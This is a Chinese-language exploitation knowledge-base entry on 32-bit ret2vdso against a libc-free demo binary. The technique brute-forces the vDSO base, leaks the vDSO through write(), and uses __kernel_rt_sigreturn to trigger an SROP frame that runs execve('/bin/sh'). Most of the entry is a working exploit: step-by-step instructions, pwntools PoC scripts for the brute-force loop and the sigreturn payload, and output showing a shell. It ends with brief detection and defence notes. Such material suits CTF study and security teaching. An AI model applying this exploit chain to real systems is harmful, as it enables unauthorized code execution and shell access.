---
id: binary-pwn-stack-ret2vdso-vdso-brute-leak-srop-rt-sigreturn
title: 32 位 ret2vdso：无 libc 无 gadget 栈溢出时爆破 vDSO 基址（1/256）并用 write 泄出 vDSO，调 __kernel_rt_sigreturn 走 SROP execve
type: scenario
domain: binary
path: binary/pwn/stack
technique: ret2vdso-vdso-brute-leak-srop-rt-sigreturn
tags:
- binary
- pwn
- srop
- vdso
- i386
- 32bit
- ret2vdso
- aslr-bruteforce
- stack
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-16'
verification:
  verified_by: V1316
  verified_at: '2026-12-16T00:34:56+08:00'
  notes: 已对照原文核对：32 位 vDSO 导出 __kernel_vsyscall(0x1050)/__kernel_rt_sigreturn(0x1080) 与 123 条 gadget、64 位 62 条；实测随机范围 0xf7ed0000-0xf7fd0000（旧内核 0xf76d9000-0xf77ce000）、1/256；手写汇编 demo 溢出+write 爆破导出 vdso.so（'a'*132+write+0+1+addr+0x2000）；SigreturnFrame(kernel='i386') 字段 cs=35/ss=ds=es=43/gs=fs=0、eip=int_0x80(0x080480a5)、'c'*160 偏移与 0x200 处 /bin/sh，均与原文一致。原文无图片；未涉及版本区间，未 set-versions。
url: /docs/binary/pwn/stack/binary-pwn-stack-ret2vdso-vdso-brute-leak-srop-rt-sigreturn/
draft: false
kb_aliases:
- ret2vdso
- vDSO SROP
- __kernel_rt_sigreturn
- vdso 爆破
- 32 位 vdso 泄露
- vdso.so 泄露
---

## 一句话结论

32 位手写汇编程序无 libc、几乎没有可用 ROP gadget 只有栈溢出时，可用 32 位 vDSO 的弱 ASLR（基址只在 `0xf7ed0000`–`0xf7fd0000` 一类区间内按 0x1000 粒度随机，共 256 页，命中率 1/256）先爆破出 vDSO 基址、借程序自带 `write()` 把 0x2000 字节 vDSO 镜像导出并解析符号（不同内核 vDSO 内容不同），再用程序内 `int 0x80` 与 vDSO 的 `__kernel_rt_sigreturn`（内含 `mov eax, 0xad; int 0x80`，0xad 即 `__NR_rt_sigreturn`）触发 SROP，伪造 SigreturnFrame 直接 `execve("/bin/sh")`。

## 原理

- **vDSO 是什么**：内核映射给用户态的虚拟共享库（vsyscall 的实现位置），导出 `__vdso_clock_gettime`/`gettimeofday`/`time`/`getcpu` 等；32 位 vDSO 还导出 `__kernel_vsyscall`、`__kernel_sigreturn`、`__kernel_rt_sigreturn` 及若干 `int 0x80` 指令。**vDSO 内容随内核版本不同**（所以必须先读出靶机的 vDSO 再用）。
- **为什么 32 位更适合 ret2vdso**：64 位 vDSO 经 ROPgadget 只有 62 条 gadget、可用极少；32 位 vDSO 有 123 条，含 `pop eax; mov eax,0x77; int 0x80`（`__NR_sigreturn`）、`mov eax,0xad; int 0x80`（`__kernel_rt_sigreturn`）和普通 `int 0x80` 等，足以当 syscall/SROP 入口。
- **vDSO ASLR 很弱**：32 位 vDSO 基址随机范围很小（原文实测新内核落在 `0xf7ed0000`–`0xf7fd0000`，旧内核 `0xf76d9000`–`0xf77ce000`，粒度 0x1000）；约 0x100000/0x1000=256 个候选页 → 1/256 概率猜中。栈上还存有 vDSO 基址与 `__kernel_vsyscall` 指针（auxv/栈），可用如 `printf("%124$p")` 的栈参数格式读出（偏移随编译/环境变化）。
- **泄漏 vDSO 的链**：手写汇编 demo 有 `read(0, buf, 0x1000); memcpy(addr[128], buf, size); write(1, addr, size); ret`——存在栈溢出（memcpy 到 128 字节栈缓冲区），NX 开、无 PIE、无 canary、静态无 libc（ldd 显示 not a dynamic executable），ROPgadget 仅 36 条。利用时返回 `write@plt/binary` 的 `write(1, guessed_vdso_addr, 0x2000)`：猜中则返回非空数据，落盘 `vdso.so` 再解析（如 `__kernel_rt_sigreturn` 偏移 0x1080、`__kernel_vsyscall` 0x1050）。
- **SROP 触发**：`__kernel_rt_sigreturn` 本身执行 `mov eax, 0xad; int 0x80`，不需要像 read 返回 0x77/15 那样凑 rax；返回地址填 `vdso_addr + vdso.symbols['__kernel_rt_sigreturn']` 即触发 sigreturn，内核按栈上 SigreturnFrame 恢复寄存器。
- **32 位 SROP frame 的坑**：`SigreturnFrame(kernel='i386')`（context.arch='i386'）；`eax=SYS_execve(11)`、`ebx="/bin/sh" 地址`、`ecx=edx=0`、`eip=程序内 int 0x80`；**cs=35(0x23)、ss/ds/es=43(0x2b)、gs=fs=0 必须正确**，否则 crash。原文 payload：`'a'*128 + p32(0) + p32(vdso_addr + __kernel_rt_sigreturn) + 'c'*160 + str(frame)`，再 ljust 到 0x200 放 `/bin/sh\0`（160 字节偏移为调试所得）；收 shell 时不要用 `recvall()`（会 EOFError 崩溃），用 `recv()` 判断。
- **边界**：vDSO 基址范围要按目标内核实测；需要能读出 vDSO（可读映射且程序有 write/可回显手段）；1/256 靠重试；若 seccomp 过滤 `rt_sigreturn`/`execve` 则失效。

## 触发条件

- 32 位 Linux ELF，存在栈溢出/可控返回地址；程序或环境里可调用 `write`/`read` 且存在 `int 0x80` 指令；无 libc 或可用 gadget 不足。
- 32 位 vDSO 地址随机化范围小（约 256 页），失败可重启进程重试。
- 能从靶机读出 vDSO 镜像（或已知同内核 vDSO）以计算 `__kernel_rt_sigreturn` 等偏移。
- 无 seccomp 阻止 rt_sigreturn 与 execve；NX 不影响 SROP。

## 利用步骤

1. 确认程序保护与可用原语（如 NX 开、无 PIE、无 canary、无 libc，有栈溢出 + `int 0x80` + 读写调用）。
2. 先测目标 vDSO 随机范围（可在本地靶机用打印栈上 vDSO 指针的小程序统计，如 `printf("%124$p")`），生成候选页列表（如 `range(0xf7ed0000, 0xf7fd0000, 0x1000)`）。
3. 爆破循环：每次新起进程，猜一个 vdso 地址，栈溢出把返回地址设成 write(1, vdso_guess, 0x2000)；返回非空数据即命中，保存 `vdso.so`。命中率约 1/256。
4. 用 ELF/objdump 解析 `vdso.so` 符号：`__kernel_rt_sigreturn`、`__kernel_vsyscall` 等；若有需要也可用其中其它 gadget。
5. 构造 SROP payload：`'a'*128 + p32(0) + p32(vdso_base + __kernel_rt_sigreturn) + 'c'*160 + str(frame)`，frame `kernel='i386'`、`eax=11`、`ebx=buf+0x200`、`ecx=0`、`edx=0`、`eip=int_0x80`、cs/ss/ds/es 按要求设置；ljust 0x200 后放 `/bin/sh\0`。
6. 发送 payload，收到 `/bin/sh` 提示后发命令（用 recv，勿 recvall），成功后 interactive。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')
elf = ELF("./ret2vdso")

# 1) 爆破 vDSO 基址并导出 vdso.so（write 返回非空即命中）
RANGE_VDSO = range(0xf7ed0000, 0xf7fd0000, 0x1000)  # 旧内核如 range(0xf76d9000, 0xf77ce000, 0x1000)
while True:
    sh = process("./ret2vdso")
    vdso_addr = random.choice(RANGE_VDSO)
    sh.send(b'a'*132 + p32(elf.symbols['write']) + p32(0) + p32(1) + p32(vdso_addr) + p32(0x2000))
    result = sh.recvall(0.1)
    if result:
        open('vdso.so', 'wb').write(result)
        break
    sh.close()
```

```python
# 2) 用 vDSO 的 __kernel_rt_sigreturn 触发 SROP
vdso = ELF("./vdso.so")
int_0x80 = 0x080480a5            # 程序内 int 0x80
frame = SigreturnFrame(kernel='i386')
frame.eax = constants.SYS_execve
frame.ebx = elf.symbols['buf'] + 0x200
frame.ecx = 0
frame.edx = 0
frame.eip = int_0x80
frame.cs = 35; frame.ss = 43; frame.ds = 43; frame.es = 43
frame.gs = 0;  frame.fs = 0

payload = b'a'*128 + p32(0) + p32(vdso_addr + vdso.symbols['__kernel_rt_sigreturn']) \
          + b'c'*40*4 + bytes(frame)
payload = payload.ljust(0x200, b'\x00') + b'/bin/sh\x00'
sh.send(payload)
```

```text
# 运行实例（节选）
[+] Success
[*] Switching to interactive mode
$ id
uid=1000(ex) gid=1000(ex) ...
```

## 变体与关联

- 32 位 SROP 基础（read 返回 0x77 置 eax 触发 sigreturn）：[[binary-pwn-stack-32bit-srop-read-return-sigreturn]]；x86-64 SROP：[[binary-pwn-stack-x64-srop-sigreturn-frame-execve]]。
- 固定地址 vsyscall 入口当 gadget：[[binary-pwn-rop-vsyscall-fixed-entry-gadget-pie-bypass]]；RouterOS 借固定地址 vdso `int 0x80` 的 ret2syscall：[[binary-pwn-stack-mikrotik-routeros-smb-netbios-cve-2018-7445-vdso-ret2syscall]]。
- 内核侧 vDSO 页 hijack 的另一种用法：[[binary-pwn-kernel-vdso-page-hijack-gettimeofday-shellcode-lpe]]。
- 边界：vDSO 地址范围随内核版本变化（原文新旧内核范围不同）；读出后需按实际 vdso 偏移计算符号；seccomp 限制时需换 syscall。

## 检测与防御

- 检测：进程短时间大量重启（1/256 爆破特征）；对 `write` 读取 vDSO 映射区间（0xf7xxxxxx 页）的行为；栈上出现 `__kernel_rt_sigreturn` 地址/伪造 sigframe 布局。
- 防御：启用 seccomp 过滤 rt_sigreturn/execve；提高 vDSO/ASLR 随机化（no 32-bit 兼容）；无 libc 程序避免留下栈溢出与任意内存读；对异常崩溃重试率做监控。
